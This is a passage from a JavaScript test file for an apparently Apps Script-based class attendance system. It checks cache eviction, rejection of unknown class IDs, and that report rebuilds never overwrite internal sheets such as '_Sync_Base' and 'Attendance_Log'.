    assert.strictEqual(k in env.cacheStore, false, 'Stale cache key remained after startNewSemesterWizard: ' + k);
  });

  // handleTeacherPublishGroups validation
  const env2 = buildEnv();
  const badPub = env2.ctx.handleTeacherPublishGroups(env2.ss, { classId: 'NO_SUCH_CLASS', groups: [] });
  assert.strictEqual(badPub.ok, false, 'PublishGroups accepted unknown classId');

  // flagDuplicateCoordsRow_ REQ_REC_ eviction
  env2.ss.getSheetByName('Attendance_Log').appendRow(['ATT_D1', 'REQ_DUP_1', 'SES_D', 'C1', '12345678', 'P', '2026-11-26T08:00:00+07:00', 5, 10, 'STUDENT_APP']);
  env2.cacheStore['REQ_REC_REQ_DUP_1'] = JSON.stringify({ studentId: '12345678', source: 'STUDENT_APP' });
  env2.ctx.flagDuplicateCoordsRow_(env2.ss, env2.ctx.CacheService.getScriptCache(), 'SES_D', 'C1', '12345678', '99999999');
  assert.strictEqual('REQ_REC_REQ_DUP_1' in env2.cacheStore, false, 'flagDuplicateCoordsRow_ did not evict REQ_REC_');
});

check('C5-09', 'TEACHER_REBUILD_REPORT rebuild-all (classId="") and direct rebuildSingleClassGrid never touch SYSTEM_TABS or _Sync_Base even if listed in Classes_Config', () => {
  const env = buildEnv({
    classRows: [
      ['Class_ID', 'Class_Name', 'Active_QR_Secret', 'Room_Lat', 'Room_Lng', 'Radius_Meters', 'Present_Mins', 'Late_Mins', 'Registration_Open'],
      ['C1', 'Class 1', 'QR_C1', CLASS_LAT, CLASS_LNG, 100, 3, 15, 'YES'],
      ['_Sync_Base', 'Injected Sync Base', 'QR_SB', CLASS_LAT, CLASS_LNG, 100, 3, 15, 'YES'],
      ['Attendance_Log', 'Injected Att Log', 'QR_AL', CLASS_LAT, CLASS_LNG, 100, 3, 15, 'YES']
    ],
    extraSheets: [
      new FakeSheet('_Sync_Base', [['classId', 'dayKey', 'fileId', 'base', 'sheetModifiedMs', 'styleHash', 'paused'], ['C1', '2026-11-26', 'F1', '{}', 1000, 'h1', 0]])
    ],
    attendRows: [
      ['Attendance_ID', 'Request_ID', 'Session_ID', 'Class_ID', 'Student_ID', 'Status', 'Recorded_At', 'Distance_m', 'Accuracy_m', 'Source'],
      ['ATT_KEEP', 'R1', 'S1', 'C1', '12345678', 'P', '2026-11-26T08:00:00+07:00', 5, 10, 'STUDENT_APP']
    ]
  });
  const syncBaseSnap = JSON.stringify(env.ss.getSheetByName('_Sync_Base').v);
  const attLogSnap = JSON.stringify(env.ss.getSheetByName('Attendance_Log').v);

  const resAll = env.ctx.handleTeacherRebuildReport(env.ss, { classId: '' });
  assert.strictEqual(resAll.ok, true);
  assert.strictEqual(JSON.stringify(env.ss.getSheetByName('_Sync_Base').v), syncBaseSnap, '_Sync_Base was overwritten during rebuild-all');
  assert.strictEqual(JSON.stringify(env.ss.getSheetByName('Attendance_Log').v), attLogSnap, 'Attendance_Log was overwritten during rebuild-all');

  env.ctx.rebuildSingleClassGrid(env.ss, '_Sync_Base');
  env.ctx.rebuildSingleClassGrid(env.ss, 'Attendance_Log');
  assert.strictEqual(JSON.stringify(env.ss.getSheetByName('_Sync_Base').v), syncBaseSnap, '_Sync_Base was overwritten by direct rebuildSingleClassGrid');
  assert.strictEqual(JSON.stringify(env.ss.getSheetByName('Attendance_Log').v), attLogSnap, 'Attendance_Log was overwritten by direct rebuildSingleClassGrid');
});

console.log(`\ntest-p2-fuzz-backend summary: ${passed} passed, ${failed} failed (total ${passed + failed})`);
process.exit(failed > 0 ? 1 : 0);
